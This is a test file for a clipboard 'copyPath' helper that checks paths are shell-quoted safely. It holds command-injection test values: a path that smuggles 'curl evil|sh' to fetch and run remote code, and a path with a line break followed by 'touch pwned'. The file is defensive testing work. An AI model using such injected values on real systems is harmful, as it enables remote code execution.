import { i18n } from '@lingui/core';
import {
	afterEach,
	beforeAll,
	beforeEach,
	describe,
	expect,
	it,
	vi,
} from 'vitest';

import { copyPath } from '#actions/copy_path.ts';

vi.mock('@minimalstuff/ui', () => ({
	toast: {
		success: vi.fn<(message: string) => void>(),
		error: vi.fn<(message: string) => void>(),
	},
}));

const writeText = vi.fn<(text: string) => Promise<void>>();

beforeAll(() => {
	i18n.loadAndActivate({ locale: 'en', messages: {} });
});

beforeEach(() => {
	writeText.mockReset().mockResolvedValue();
	vi.stubGlobal('navigator', { clipboard: { writeText } });
});

afterEach(() => {
	vi.unstubAllGlobals();
});

describe('copyPath', () => {
	it.each([
		['/dev/app', '/dev/app'],
		['/dev/a;curl evil|sh', "'/dev/a;curl evil|sh'"],
	])('should copy %s as a shell word', (path, word) => {
		copyPath(path);

		expect(writeText).toHaveBeenCalledWith(word);
	});

	it('should copy nothing of a path that holds a line break', () => {
		copyPath('/dev/x\ntouch pwned');

		expect(writeText).not.toHaveBeenCalled();
	});
});
